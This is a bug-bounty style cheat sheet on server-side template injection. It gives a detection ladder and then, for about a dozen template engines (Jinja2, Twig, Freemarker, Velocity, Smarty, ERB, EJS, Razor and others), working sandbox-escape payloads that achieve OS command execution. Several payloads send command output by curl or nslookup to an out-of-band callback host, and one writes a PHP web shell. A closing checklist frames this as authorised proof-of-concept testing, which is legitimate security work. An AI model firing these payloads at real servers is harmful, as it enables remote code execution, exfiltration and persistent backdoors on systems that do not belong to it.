# Server-Side Template Injection (SSTI) — Deep Reference

> User input is concatenated into a server-side template and evaluated by the engine. Detect with the
> `{{7*7}}` polyglot ladder, identify the engine, then escape the sandbox to OS command execution. Covers
> Jinja2, Twig, Freemarker, Velocity, Smarty, Handlebars, ERB, EJS, Pug/Jade, Mako, Thymeleaf, Razor.

---

## WHERE IT LIVES

```
Anything rendered server-side AWAY from the input box is the trap:
  display name / username        → rendered in greetings, emails, admin views
  profile bio / company / title  → rendered on profile pages, PDFs
  email subject / body templates → "{{ user.name }}" style mail merge
  invoice / report / export      → PDF/HTML report generators
  custom error / 404 pages, page titles, URL slugs
  "preview" / "test" template features (CMS, email builders, no-code tools)  ← high value
  markdown/markup renderers that expose template options  ← GitLab Kramdown $20k
```
**White-box signals**: `render_template_string` (Flask/Jinja2), `Template(...).render(user_input)`,
`new Twig\Environment` with user data in the *template*, `Velocity.evaluate`, `freemarker.Template`,
`ERB.new(user_input).result`, `eval`-style template option passthrough.

---

## STEP 1 — DETECTION (polyglot ladder)

Paste this single polyglot; the breakage/output fingerprints the family:
```
${{<%[%'"}}%\.
```
Then the math probe narrows the engine. **Verify in the RAW HTTP response**, not the rendered DOM
(client-side `{{ }}` frameworks like Angular/Vue produce false positives):
```
{{7*7}}        → 49        Jinja2 / Twig / Nunjucks / Jinjava (server-side)
{{7*'7'}}      → 7777      Jinja2 (Python)        | 49 → Twig (PHP)
${7*7}         → 49        Freemarker / Velocity / Spring EL / Thymeleaf / JSP-EL / Groovy (Java)
${{7*7}}       → 49        some EL / Thymeleaf
#{7*7}         → 49        Ruby (slim) / Thymeleaf #{} / JSF
<%= 7*7 %>     → 49        ERB (Ruby) / EJS (JS)
@(7*7)         → 49        Razor (.NET)
{7*7}          → 49        Smarty (older) / generic
*{7*7}         → 49        Thymeleaf
#{7*7}, %{}    → varies     Struts/OGNL  (try %{7*7})
```
If `{{7*7}}` renders but engine-specific exploits fail, check it isn't **client-side** templating (look at
`document` source vs network response) — that's a false positive, not SSTI.

---

## STEP 2 — ENGINE → RCE (sandbox escape, OOB-confirmed)

All payloads use a read-only `id` exfiltrated over OOB where possible.

### Jinja2 (Python)
```python
# Distinguisher: {{7*'7'}} == 7777
{{ cycler.__init__.__globals__.os.popen('id').read() }}                      # modern, short
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('curl http://CB.oast.fun/`id`').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}  # Flask
{{ lipsum.__globals__.os.popen('id').read() }}
{{ get_flashed_messages.__globals__.__builtins__.__import__('os').popen('id').read() }}
# Legacy subclass walk (when builtins filtered):
{{ ''.__class__.__mro__[1].__subclasses__() }}   # find Popen index, then:
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate() }}
# Filter-bypass (attr() / [] / |attr):
{{ ''['\x5f\x5fclass\x5f\x5f'] }} ; {{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f') }}
```

### Twig (PHP)
```twig
{# Distinguisher: {{7*'7'}} == 49 #}
{{ ['id'] | filter('system') }}
{{ ['id','-a'] | map('system') | join }}
{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('curl http://CB.oast.fun/`id`') }}
{{ ['id'] | sort('passthru') }}
{{ attribute(_self.env, 'registerUndefinedFilterCallback', ['system']) }}{{ attribute(_self.env,'getFilter',['id']) }}
```

### Freemarker (Java)
```
${7*7}  → 49
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("curl http://CB.oast.fun/`id`") }
${"freemarker.template.utility.Execute"?new()("id")}
<#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder",["id"]).start()}
```

### Velocity (Java)
```
#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))
#set($chr=$x.class.forName('java.lang.Character'))
#set($ex=$rt.getRuntime().exec('id'))$ex.waitFor()
#set($e=$x.class.forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null))$e.exec("nslookup `hostname`.CB.oast.fun")
```

### Spring EL / Thymeleaf / OGNL (Struts)
```
# Thymeleaf (preprocessing __${...}__):
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
${T(java.lang.Runtime).getRuntime().exec('curl http://CB.oast.fun/x')}
# OGNL / Struts:
%{(#a=@java.lang.Runtime@getRuntime().exec('id'))}
```

### Smarty (PHP)
```smarty
{7*7}  → 49
{system('id')}
{php}system('curl http://CB.oast.fun/`id`');{/php}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET[c]); ?>",self::clearConfig())}
```

### ERB / EJS / Pug / Mako / Handlebars
```erb
ERB (Ruby):   <%= `id` %>   |   <%= system('curl http://CB.oast.fun/`id`') %>   |   <%= IO.popen('id').read %>
EJS (JS):     <%= global.process.mainModule.require('child_process').execSync('id') %>
Pug/Jade:     #{global.process.mainModule.require('child_process').execSync('id')}
Mako (Py):    ${ __import__('os').popen('id').read() }   |   <% import os %>${os.popen('id').read()}
Handlebars:   {{#with "s" as |s|}}...require('child_process').execSync('id')...{{/with}}  (prototype-walk gadget)
Nunjucks:     {{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
Razor (.NET): @{ System.Diagnostics.Process.Start("cmd","/c nslookup %COMPUTERNAME%.CB.oast.fun"); }
```

---

## STEP 3 — FALSE-POSITIVE GUARD

| Observation | Check |
|-------------|-------|
| `{{7*7}}` → 49 in browser | Is it client-side (Angular/Vue/Handlebars in browser)? Confirm in the RAW network response. |
| Math works, exec fails | Sandboxed engine (e.g. Twig sandbox, Jinja2 SandboxedEnvironment) — try filter-bypass gadgets; may be limited to data disclosure. |
| Reflected only | Confirm server *evaluates* (`{{7*7}}`→49), not just reflects `{{7*7}}` literally. |
| OOB callback | Carried command output? If only a hit, could be SSRF inside the template (`UTL`/`fetch`) — exfil `id`. |

---

## REAL-REPORT CALLOUT

- **GitLab $20k** — RCE via **unsafe inline Kramdown options** when rendering certain Wiki pages. A
  markdown renderer exposed template-option evaluation. Markup/markdown/report/email renderers are SSTI
  hotspots — test every server-rendered field, not just obvious template inputs.

---

## SAFE-PoC CHECKLIST

```
[ ] Confirmed SERVER-side eval (raw response), not client-side templating
[ ] Engine identified via the math ladder before firing exec gadgets
[ ] RCE proven by OOB callback carrying command output (read-only id/hostname)
[ ] Unique CB subdomain per field; no destructive ops, no real-user data
[ ] Captured raw request/response + Collaborator log for the report
```
